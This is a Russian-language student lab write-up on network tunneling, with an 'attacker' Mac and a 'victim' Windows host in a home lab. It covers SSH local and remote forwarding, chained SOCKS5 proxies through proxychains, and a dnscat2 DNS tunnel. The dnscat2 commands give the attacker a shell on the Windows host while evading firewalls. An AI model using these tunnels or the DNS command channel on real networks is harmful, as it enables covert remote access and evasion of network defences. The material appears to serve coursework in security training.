# Лабораторная 3 — Туннелирование

- **Mac (Атакующий):** 192.168.0.154
- **Windows (Жертва):** 192.168.0.189

---

## 3.1 SSH-туннели (Local и Remote)

**Local Forwarding (NfL):**
Проброс порта 8080 с Windows на локальный порт 9090 Mac.
```bash
ssh -N -f -L 9090:localhost:8080 пк@192.168.0.189
```
**Пруф:** [curl http://localhost:9090 на Mac](./proof/3.1-local-forward.txt)

**Remote Forwarding (NfR):**
Проброс порта 8081 с Mac на локальный порт 9091 Windows.
```bash
ssh -N -f -R 9091:localhost:8081 пк@192.168.0.189
```
**Пруф:** [curl http://localhost:9091 на Windows](./proof/3.1-remote-forward.txt)

---

## 3.2 SOCKS5-прокси + proxychains

Цепочка из двух SOCKS5-прокси (Mac -> Windows -> Docker).

**Создание хопов:**
```bash
# Хоп 1: SOCKS5 на Windows (порт 1080)
ssh -N -f -D 1080 пк@192.168.0.189

# Хоп 2: SOCKS5 в Docker через первый хоп (порт 1081)
ssh -N -f -D 1081 -o ProxyCommand="nc -X 5 -x 127.0.0.1:1080 %h %p" root@localhost -p 2222
```

**Настройка proxychains.conf:**
```text
socks5 127.0.0.1 1080
socks5 127.0.0.1 1081
```

**Проверка:**
```bash
proxychains4 -f proxychains.conf curl http://ifconfig.me
```
**Пруф:** [Вывод proxychains](./proof/3.2-proxychains.txt)

---

## 3.3 dnscat2-туннель

Инкапсуляция трафика в DNS-запросы (порт 53 UDP) для обхода файрволов.

**Запуск сервера (Mac):**
```bash
docker run --rm -it -p 53:53/udp arno0x0x/dnscat2
```

**Запуск клиента (Windows):**
```powershell
dnscat --dns server=192.168.0.154 --secret=SECRET
```

**Пруф:** [Получение шелла Windows через dnscat2](./proof/3.3-dnscat2.txt)